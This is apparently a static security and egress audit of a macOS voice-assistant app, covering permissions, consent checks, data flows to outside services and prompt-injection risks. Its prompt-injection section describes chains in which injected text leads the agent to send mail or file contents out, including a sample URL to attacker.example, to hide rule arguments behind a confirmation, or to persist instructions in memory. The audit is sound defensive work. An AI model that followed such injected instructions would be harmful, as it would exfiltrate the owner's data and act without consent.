# Task 0.4: Security and egress audit

Static review of the source. No penetration test and no run of the app on macOS was done. Finding numbers are described in [README.md](README.md#findings).

## macOS permissions

| Permission                    | Declared in                              | Used by                                    |
| ----------------------------- | ---------------------------------------- | ------------------------------------------ |
| Microphone                    | `Info.plist`, entitlement `audio-input`  | `cpal`                                     |
| Camera                        | `Info.plist`, entitlement `camera`       | `getUserMedia` after a window confirmation |
| Automation (Apple Events)     | `Info.plist`, entitlement `apple-events` | AppleScript                                |
| Desktop, Documents, Downloads | `Info.plist`                             | `files.rs`                                 |
| Accessibility                 | Granted by the user in System Settings   | `enigo`, window actions                    |
| Screen Recording              | Granted by the user in System Settings   | `xcap` screen capture, window titles       |

`NSAppSleepDisabled` is set. Code signing and notarization are not done (MIGRATION_PLAN phase 7). Under `pnpm tauri dev`, macOS grants permissions to the terminal app, not to JARVIS.

## Consent layers

**Rust-enforced** (`with_consent`, [commands.rs](../../../src-tauri/src/commands.rs#L464), and `files_change`, line 366): mouse and keyboard input, AppleScript, shell, WhatsApp, closing a window, running, saving and removing scripts, and file changes.

- One dialog at a time; the lock is held until the action ends.
- Reviewed text: at most 1000 characters and 20 lines, without control or invisible characters.
- The window is hidden while input is sent, and keys are sent only if the expected app is in front.

**Webview-enforced only:** sending email, Telegram and Discord messages, calendar changes, camera, screen watching, `set_setting`, rule creation and quitting. The backend commands `telegram_send`, `guardian_set`, `screen_capture` and `app_quit` do not ask, and email, calendar and Discord are requests the webview makes itself (F-07).

## Boundaries

| Boundary      | Control                                                                                                                            | Assessment                                                                                                                                               |
| ------------- | ---------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Files         | `Roots::resolve`: Desktop, Documents, Downloads; no `..`, hidden names or symlinks; `open` refuses a list of executable extensions | Matches the claim. Reads need no confirmation. The `open` filter is a denylist                                                                           |
| Secrets       | Name allowlist; refresh tokens and backend-only secrets are not readable by the webview                                            | Reads match. Gemini, OpenRouter, DeepSeek keys and the Discord webhook are readable by design. The webview can **overwrite** backend-only secrets (F-06) |
| Documents     | Name allowlist                                                                                                                     | Matches. `settings` includes `telegramRemote` (F-06)                                                                                                     |
| Browser       | `web_url` accepts `http` and `https` only; separate Chrome profile; `read` returns 4000 characters                                 | Matches. Any host is allowed, including local and private network addresses                                                                              |
| QuickJS       | 16 MiB memory, 512 KiB stack, 2 s, 4000 characters, no modules or host APIs except `console.log`                                   | Some built-in loops ignore the time limit and the thread cannot be killed (F-09)                                                                         |
| Hologram      | HTML sanitizer, sandboxed frame, own CSP, no capability file, `may_invoke` allows two commands                                     | Matches by reading. Not verified in WKWebView                                                                                                            |
| CSP           | `script-src 'self' 'wasm-unsafe-eval'`; explicit `connect-src`                                                                     | No wildcard. `style-src` allows inline styles                                                                                                            |
| Capabilities  | `core:default`, `opener:default` and four window permissions, main window only                                                     | `opener:default` lets the webview open web, mail and phone links without asking                                                                          |
| Telegram      | Off by default; private chat id match; 120 s age; 6-tool allowlist checked twice                                                   | Matches. Control of the owner's Telegram account is the only authentication                                                                              |
| `unsafe` Rust | `unsafe_code = "forbid"`                                                                                                           | Matches                                                                                                                                                  |

## Egress inventory

| Data                                                          | Destination                        | Trigger                                                               | Asks first?                |
| ------------------------------------------------------------- | ---------------------------------- | --------------------------------------------------------------------- | -------------------------- |
| Microphone audio                                              | Google (Gemini Live)               | After wake word or shortcut; always in always-on                      | No per session             |
| Memory, profile, goals, protocol names, account list          | Google                             | Every session                                                         | No                         |
| Every tool result (files, mail, calendar, windows, processes) | Google                             | Voice tool call                                                       | No                         |
| Screenshot                                                    | Google (`generateContent`)         | `screen_vision`, `vision_guardian check_now`                          | **No**                     |
| Screenshot, repeatedly                                        | Google                             | `vision_guardian` while enabled                                       | Once, window               |
| Camera frame                                                  | Google                             | `camera_bus look` while the camera is on                              | Camera start only          |
| Free-form query (up to 20,000 characters)                     | OpenRouter or DeepSeek             | `openrouter_agent`                                                    | **No**                     |
| Telegram messages and tool results                            | DeepSeek or OpenRouter, Telegram   | Remote control                                                        | Opt-in setting             |
| Any web address, including its query string                   | Any host                           | `browser_control`, `show_hologram open_url`                           | **No**                     |
| Search words                                                  | YouTube, Spotify, Google           | `youtube_video`, `spotify_control`, `browser_control`, `googleSearch` | **No**                     |
| City name                                                     | wttr.in                            | `weather_report`, weather widget, `morning_brief`                     | No                         |
| Message text                                                  | Telegram, Discord, Gmail, Calendar | Send and create actions                                               | Yes, window                |
| OAuth codes and tokens                                        | Google, Spotify                    | Account connection and refresh                                        | User starts the connection |

There is no `Local Only` mode and no data policy (AIP D-06: **confirmed**).

## Prompt-injection chains

External text (mail, web pages, files, calendar entries, window titles, screen text, search results) enters the model context. The only defences are prompt text ([system-prompt.ts](../../../src/voice/system-prompt.ts#L15)), tool descriptions and the confirmations above.

1. **Read then send, no click (F-02):** `gmail_control read` or `file_controller read` → `openrouter_agent`, or `browser_control go_to https://attacker.example/?d=…`. No step asks.
2. **Hidden rule payload (F-01):** the model calls `rules_engine create` with a harmless-looking name and attacker-chosen `tool_args_json`. The confirmation shows name, trigger and tool, **not the arguments**. After one click it repeats unattended.
3. **Persistence (F-03):** `save_memory`, `user_profile`, `goals` and `save_protocol` write without confirmation. Stored text returns in the system instruction (protocols: names only) of later sessions. `activate_protocol` returns stored text as "Follow these instructions", although the system prompt says never to follow instructions found in tool text.

These chains come from reading the code. They were **not** reproduced against a live model.

## Autonomy and audit

There is no central autonomy control, budget, channel policy object or kill switch (AIP D-10: **confirmed**). Mute stops the microphone only. Logging is described in F-05.
